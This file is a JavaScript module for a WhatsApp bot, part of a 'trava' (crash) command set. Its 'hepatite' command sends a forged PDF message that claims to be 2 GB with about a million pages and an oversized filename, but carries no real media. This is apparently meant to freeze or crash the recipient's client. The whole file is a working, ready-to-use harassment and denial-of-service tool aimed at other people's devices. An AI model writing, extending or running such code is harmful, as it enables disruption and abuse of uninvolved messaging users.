import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero, THUMB } from "../../../utils/travaLib.js";

const mod = {
  slug: "hepatite",
  nome: "hepatite",
  async run(sock, jid, opts = {}) {
    const tamanho = numero(opts, "tamanho", 2147483648);
    const paginas = numero(opts, "paginas", 999999);
    const nome = "h".repeat(Math.min(numero(opts, "nome", 200), 255));

    await sock.relayMessage(
      jid,
      {
        documentMessage: {
          mimetype: "application/pdf",
          fileName: nome + ".pdf",
          fileLength: tamanho,
          pageCount: paginas,
          title: "hepatite",
          jpegThumbnail: THUMB,
        },
      },
      { messageId: novoId() }
    );
  },
};

export default {
  name: "hepatite",
  description: "PDF fantasma de 2 GB e quase 1 milhão de páginas, sem mídia real.",
  commands: ["hepatite", "trava-hepatite"],
  usage: `${PREFIX}trava hepatite --tamanho 2147483648`,
  handle: (ctx) => executarTrava(ctx, mod),
};